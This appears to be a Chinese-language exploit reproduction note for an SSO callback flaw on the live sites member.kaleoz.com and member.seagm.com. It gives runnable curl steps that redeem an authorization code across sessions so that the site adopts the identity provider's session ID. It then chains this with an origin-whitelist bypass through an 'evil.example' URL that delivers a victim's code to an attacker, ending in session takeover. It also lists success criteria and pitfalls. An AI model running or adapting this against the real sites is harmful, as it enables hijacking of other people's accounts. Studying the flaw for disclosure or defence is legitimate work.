# KALEOZ callback 授权码跨会话兑换 → 会话 ID 采纳

## 前提
- 匿名可达，无需账号。3 个独立 cookie 罐模拟 3 个浏览器。

## 步骤
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
# 1) 攻击者会话取 sstr
curl -sS -c jarA -A "$UA" https://member.kaleoz.com/login -o a.html
SSTRA=$(grep -o 'sstr=[a-f0-9]*' a.html | head -1 | cut -d= -f2)
curl -sS -c jarB -A "$UA" https://member.kaleoz.com/login -o b.html   # 另一独立会话
SSTRB=$(grep -o 'sstr=[a-f0-9]*' b.html | head -1 | cut -d= -f2)

# 2) IdP 为 sstrA 签发 code（匿名，第三个空闲会话 jarC）
curl -sS -c jarC -A "$UA" "https://member.seagm.com/sso/kaleoz/authorize?sstr=$SSTRA&origin=https%3A%2F%2Fmember.kaleoz.com%2Fcallback%2Fseagm-auth" -o idp.html -D idp.hdr
CODE=$(grep -o 'code%3D[A-Za-z0-9_-]*' idp.html | head -1 | sed 's/code%3D//')
grep -i seagm_store_id idp.hdr    # 记下 IdP 会话 id

# 3) 用另一会话的 sstr 兑换（核心）
curl -sS -b jarB -c jarB -A "$UA" -D - -o /dev/null \
  "https://member.kaleoz.com/callback/seagm-auth?code=$CODE&sstr=$SSTRB"
# 判据：302 Location https://www.kaleoz.com；Set-Cookie kaleoz_store_sess_id == 步骤2 的 seagm_store_id

# 4) 对照：随机 code → 200/5397B expired；同 code 二次兑换 → 200/5394B Authorization Failed（一次性）
```

## 判据
- 302 + `Location: https://www.kaleoz.com` + `Set-Cookie: csrf_token=…` + `kaleoz_store_sess_id=<IdP 的 seagm_store_id>`。
- 只有 `kaleoz_store_sess_id` 与 IdP 的 `seagm_store_id` 逐字符相同，才说明会话 ID 被直接采纳（不是新建）。

## 利用链
`/sso/kaleoz/authorize` origin 白名单绕过（`https://evil.example\@member.kaleoz.com/cb`，kb: member-seagm-sso-authorize-origin-backslash-whitelist-bypass）令受害者在攻击者域接收 `?code=…&sstr=…` → 攻击者用自己 /login 的 sstr 在 `/callback/seagm-auth` 兑换 → 得到受害者会话。

## 坑
- code 一次性：拿到立即兑，重复兑回「Authorization Failed」。
- 兑换需要当前浏览器会话已有 sstr（先 GET /login 一次）。
- www.kaleoz.com 对代理/无浏览器 IP 常回 CF challenge，不影响 callback 判定。
- 端到端接管需真实已登录 IdP 会话；自控账号重建登录态会被 `/sso/login/do` 的 CF challenge 挡（GET /sso%2flogin 可达）。